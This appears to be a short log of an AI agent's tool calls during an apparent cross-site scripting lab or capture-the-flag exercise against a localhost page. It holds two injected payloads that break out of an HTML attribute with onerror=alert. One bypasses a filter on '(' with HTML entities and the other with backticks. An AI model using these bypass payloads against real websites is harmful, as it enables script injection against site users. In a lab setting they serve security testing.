# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"xss_entity_probe","params":{"identifier":"xss_entity_probe","query":{"name":"\" onerror=alert\u0026#40;'XSS'\u0026#41; x=\""},"timeout":10,"url":"http://127.0.0.1:32957/page"},"reason":"用 HTML 实体绕过 '(' 过滤","tool_name":"do_http_request"},{"identifier":"xss_backtick_probe","params":{"identifier":"xss_backtick_probe","query":{"name":"\" onerror=alert`XSS` x=\""},"timeout":10,"url":"http://127.0.0.1:32957/page"},"reason":"用模板字符串绕过 '(' 过滤","tool_name":"do_http_request"}],"identifier":"xss_entity_and_backtick_probe"}
```

